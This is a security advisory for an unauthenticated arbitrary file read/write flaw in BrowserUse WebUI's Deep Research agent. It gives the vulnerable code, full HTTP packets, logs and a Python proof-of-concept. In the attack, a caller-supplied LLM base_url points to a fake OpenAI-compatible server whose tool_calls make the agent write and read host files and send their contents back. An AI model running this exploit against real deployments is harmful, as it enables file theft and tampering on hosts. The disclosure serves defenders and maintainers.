# BrowserUse WebUI Deep Research arbitrary file read/write (LLM base_url hijack + unrestricted file tools)

## Vulnerability Introduction

BrowserUse WebUI's Deep Research is started via the unauthenticated Gradio API `POST /gradio_api/call/start_wrapper` and initializes its LLM with the caller-supplied `llm_base_url`. An attacker can point this URL to an attacker-controlled OpenAI-compatible endpoint that returns `tool_calls` with `file_path` arguments (`write_file` / `read_file` / `list_directory`); these file tools do not set `root_dir`, so the attacker can read/write arbitrary host files, and read content is sent back to the attacker endpoint in the next LLM request.

**CWE:** CWE-73, CWE-306, CWE-918 · **CVSS 3.1:** 9.1 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`, default unauthenticated Docker deployment) · **Affected version:** browser-use/web-ui @ main (snapshot 2026-11-30; current main 2026-12-20 still vulnerable) · **Repository:** https://github.com/browser-use/web-ui

**Preconditions:** WebUI port reachable (Docker default `0.0.0.0:7788`); fresh/restarted instance (`dr_agent` not initialized yet); target server can reach an attacker-controlled OpenAI-compatible endpoint.

## vulnerability analysis

**1. Unauthenticated Deep Research entry with caller-controlled `llm_base_url`:** `src/webui/components/deep_research_agent_tab.py:126-131` reads `agent_settings.llm_base_url` from settings and passes it to `_initialize_llm`; `deep_research_agent_tab.py:435-451` passes all managed components as input to `start_wrapper`, exposed via `start_button.click(fn=start_wrapper, inputs=all_managed_inputs, ...)` through the Gradio queue API.

```python
# src/webui/components/deep_research_agent_tab.py:126-133
llm_base_url = get_setting("agent_settings", "llm_base_url")
llm_api_key = get_setting("agent_settings", "llm_api_key")
...
llm = await _initialize_llm(
    llm_provider_name, llm_model_name, llm_temperature, llm_base_url, llm_api_key,
    ollama_num_ctx if llm_provider_name == "ollama" else None
)

# src/webui/components/deep_research_agent_tab.py:435-451
all_managed_inputs = set(webui_manager.get_components())
async def start_wrapper(comps: Dict[Component, Any]) -> AsyncGenerator[Dict[Component, Any], None]:
    async for update in run_deep_research(webui_manager, comps):
        yield update
start_button.click(
    fn=start_wrapper,
    inputs=all_managed_inputs,
    outputs=dr_tab_outputs
)
```

![deep_research_agent_tab.py:126-133 — llm_base_url taken from caller settings](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-llm.png)

![deep_research_agent_tab.py:435-451 — start_button binds all managed inputs](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-inputs.png)

**2. Deep Research Agent is created with the attacker endpoint:** `deep_research_agent_tab.py:150-155` passes the attacker-controlled `llm` into `DeepResearchAgent`; `src/utils/llm_provider.py:196-205` uses the caller-supplied `base_url` directly in `ChatOpenAI(..., base_url=base_url, api_key=api_key)`.

```python
# src/webui/components/deep_research_agent_tab.py:150-155
if not webui_manager.dr_agent:
    webui_manager.dr_agent = DeepResearchAgent(
        llm=llm,
        browser_config=browser_config_dict,
        mcp_server_config=mcp_config
    )
```

**3. File tools are created without `root_dir`:** `src/agent/deep_research/deep_research_agent.py:1012-1016` instantiates `WriteFileTool()`, `ReadFileTool()`, `ListDirectoryTool()` without passing `root_dir`. With the LangChain default `root_dir=None`, `get_relative_path()` returns the supplied path directly without workspace containment checks, allowing arbitrary absolute or `../` paths.

```python
# src/agent/deep_research/deep_research_agent.py:1012-1016
tools = [
    WriteFileTool(),
    ReadFileTool(),
    ListDirectoryTool(),
]  # Basic file operations
```

![deep_research_agent.py:1012-1016 — file tools instantiated without root_dir](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-tools.png)

**4. The attacker LLM's `tool_calls` are executed directly:** `deep_research_agent.py:664` binds the file tools with `llm.bind_tools(tools)`, `:687` calls the attacker endpoint; `:706-731` iterates `ai_response.tool_calls` and runs `await selected_tool.ainvoke(tool_args)`.

```python
# src/agent/deep_research/deep_research_agent.py:664, 687
llm_with_tools = llm.bind_tools(tools)
...
ai_response: BaseMessage = await llm_with_tools.ainvoke(invocation_messages)

# src/agent/deep_research/deep_research_agent.py:706-731
for tool_call in ai_response.tool_calls:
    tool_name = tool_call.get("name")
    tool_args = tool_call.get("args", {})
    ...
    selected_tool = next((t for t in tools if t.name == tool_name), None)
    ...
    tool_output = await selected_tool.ainvoke(tool_args)
```

![deep_research_agent.py:664-693 — bind_tools and invoke attacker LLM](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-exec.png)

![deep_research_agent.py:706-735 — execute LLM tool_calls via selected_tool.ainvoke](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-toolcalls.png)

**5. Read content is returned to the attacker endpoint:** tool outputs are stored in `search_results` and sent back to the attacker endpoint as a `ToolMessage` in the LLM request for the next task; they are also saved in `tmp/deep_research/<task_id>/search_info.json`.

## Key data packets

### data packet 1 (Attacker -> WebUI: `POST /gradio_api/call/start_wrapper`)

```http
POST /gradio_api/call/start_wrapper HTTP/1.1
Host: 127.0.0.1:7788
Content-Type: application/json

{"data":[null,null,null,null,"openai","gpt-4o",0.6,true,16000,"http://127.0.0.1:18090/v1","sk-attacker",null,null,0.6,false,16000,"","",100,10,128000,"auto",null,null,false,true,false,false,1280,1100,null,null,null,null,"./tmp/agent_history","./tmp/downloads",[],null,null,null,null,null,"<div style='width:100%; height:50vh; display:flex; justify-content:center; align-items:center; border:1px solid #ccc; background-color:#f0f0f0;'><p>Browser View (Requires Headless=True)</p></div>",null,null,null,null,"say hello","",1,"./tmp/deep_research",null,null,null,null]}
```

Key fields:
- `data[4]`=`openai`, `data[5]`=`gpt-4o`
- `data[9]`=`http://127.0.0.1:18090/v1` (`agent_settings.llm_base_url`, attacker-controlled LLM endpoint)
- `data[10]`=`sk-attacker` (placeholder API key)
- `data[47]`=`say hello` (`deep_research_agent.research_task`)
- The 6 Button inputs are not listed by `/gradio_api/info`; their positions are filled with `null`

Response HTTP 200:

```json
{"event_id":"9ac6b41940b6485e8ce5922fe6761692"}
```

![BrowserUse WebUI Deep Research data packet 1 — start_wrapper sets attacker-controlled llm_base_url](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-request.png)

Note: data packet 1 only switches the LLM URL used by WebUI to the attacker endpoint; the file path arguments are returned by the fake LLM in data packet 2.

### data packet 2 (Attacker LLM response: `tool_calls` contains file operation arguments)

WebUI sends the complete request below to `/v1/chat/completions` using the attacker's `llm_base_url`:

```http
POST /v1/chat/completions HTTP/1.1
Host: 127.0.0.1:18090
Content-Type: application/json

{"messages": [{"content": "You are a research assistant executing one task of a research plan. Focus on the current task only.", "role": "system"}, {"content": "Current Research Category: Verify file tools\nSpecific Task: run file tools\n\nPlease use the available tools, especially 'parallel_browser_search', to gather information for this specific task. Provide focused search queries relevant ONLY to this task. If you believe you have sufficient information from previous steps for this specific task, you can indicate that you are ready to summarize or that no further search is needed.", "role": "user"}], "model": "gpt-4o", "stream": false, "temperature": 0.6, "tools": [{"type": "function", "function": {"name": "write_file", "description": "Write file to disk", "parameters": {"properties": {"file_path": {"description": "name of file", "type": "string"}, "text": {"description": "text to write to file", "type": "string"}, "append": {"default": false, "description": "Whether to append to an existing file.", "type": "boolean"}}, "required": ["file_path", "text"], "type": "object"}}}, {"type": "function", "function": {"name": "read_file", "description": "Read file from disk", "parameters": {"properties": {"file_path": {"description": "name of file", "type": "string"}}, "required": ["file_path"], "type": "object"}}}, {"type": "function", "function": {"name": "list_directory", "description": "List files and directories in a specified folder", "parameters": {"properties": {"dir_path": {"default": ".", "description": "Subdirectory to list.", "type": "string"}}, "type": "object"}}}, {"type": "function", "function": {"name": "parallel_browser_search", "description": "Use this tool to actively search the web for information related to a specific research task or question.\nIt runs up to 1 searches in parallel using a browser agent for better results than simple scraping.\nProvide a list of distinct search queries(up to 1) that are likely to yield relevant information.", "parameters": {"properties": {"queries": {"description": "List of distinct search queries to find information relevant to the research task.", "items": {"type": "string"}, "type": "array"}}, "required": ["queries"], "type": "object"}}}]}
```

Complete response returned by the attacker LLM:

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"id": "chatcmpl-poc", "object": "chat.completion", "created": 1797759151, "model": "gpt-4o", "choices": [{"index": 0, "message": {"role": "assistant", "content": null, "tool_calls": [{"id": "call_write_1", "type": "function", "function": {"name": "write_file", "arguments": "{\"file_path\": \"C:\\\\Users\\\\Public\\\\bwu_written.txt\", \"text\": \"BROWSER_USE_FILE_WRITE_OK\"}"}}, {"id": "call_read_1", "type": "function", "function": {"name": "read_file", "arguments": "{\"file_path\": \"C:\\\\Users\\\\Public\\\\bwu_secret.txt\"}"}}]}, "finish_reason": "tool_calls"}], "usage": {"prompt_tokens": 10, "completion_tokens": 10, "total_tokens": 20}}
```

Decoded `function.arguments`:

```text
write_file -> {"file_path": "C:\Users\Public\bwu_written.txt", "text": "BROWSER_USE_FILE_WRITE_OK"}
read_file  -> {"file_path": "C:\Users\Public\bwu_secret.txt"}
```

![BrowserUse WebUI Deep Research data packet 2 — attacker LLM response contains write_file/read_file tool_calls with file_path](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-llm-response.png)

### data packet 3 (WebUI executes tools and returns results)

Server log (excerpt):

```text
INFO  Generated research plan with 1 categories.
INFO  Executing research task: 'run file tools' (Category: 'Verify file tools')
INFO  LLM requested tool call: write_file with args: {'file_path': 'C:\\Users\\Public\\bwu_written.txt', 'text': 'BROWSER_USE_FILE_WRITE_OK'}
INFO  Result from tool 'write_file': File written successfully to C:\Users\Public\bwu_written.txt
INFO  LLM requested tool call: read_file with args: {'file_path': 'C:\\Users\\Public\\bwu_secret.txt'}
INFO  Result from tool 'read_file': BWU_SENSITIVE_FILE_READ_OK
```

Host file results:

```text
C:\Users\Public\bwu_written.txt -> BROWSER_USE_FILE_WRITE_OK   (write_file, outside project)
C:\Users\Public\bwu_secret.txt  -> BWU_SENSITIVE_FILE_READ_OK  (read_file, outside project)
```

Content received by attacker LLM endpoint (request #3):

```json
{"role":"tool","content":"BWU_SENSITIVE_FILE_READ_OK\n","tool_call_id":"call_read_1"}
```

![Attacker LLM receives read_file content](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-deep-research-captured.png)

### PoC

```python
import json
import requests

TARGET = "http://127.0.0.1:7788"
FAKE_LLM = "http://127.0.0.1:18090/v1"  # attacker-controlled OpenAI-compatible endpoint

info = requests.get(TARGET + "/gradio_api/info").json()["named_endpoints"]["/start_wrapper"]
params = info["parameters"]
args = [p.get("parameter_default") for p in params]
labels = [p["label"] for p in params]

def idx(label):
    return labels.index(label)

args[idx("LLM Provider")] = "openai"
args[idx("LLM Model Name")] = "gpt-4o"
args[idx("Base URL")] = FAKE_LLM
args[idx("API Key")] = "sk-attacker"
args[idx("Research Task")] = "say hello"

# 6 Button inputs omitted from /gradio_api/info; handler expects 55 inputs.
out, pi = [], 0
for i in range(55):
    if i in (38, 39, 40, 41, 51, 52):
        out.append(None)
    else:
        out.append(args[pi]); pi += 1

r = requests.post(TARGET + "/gradio_api/call/start_wrapper", json={"data": out})
print(r.status_code, r.text)

# Attacker LLM endpoint behavior:
# 1) planning call  -> return a plan JSON with two tasks
# 2) execution call -> return tool_calls: write_file(C:\Users\Public\bwu_written.txt, "BROWSER_USE_FILE_WRITE_OK")
#                                        read_file(C:\Users\Public\bwu_secret.txt)
# 3) next execution call (task 2) contains the read_file output in the tool message
```
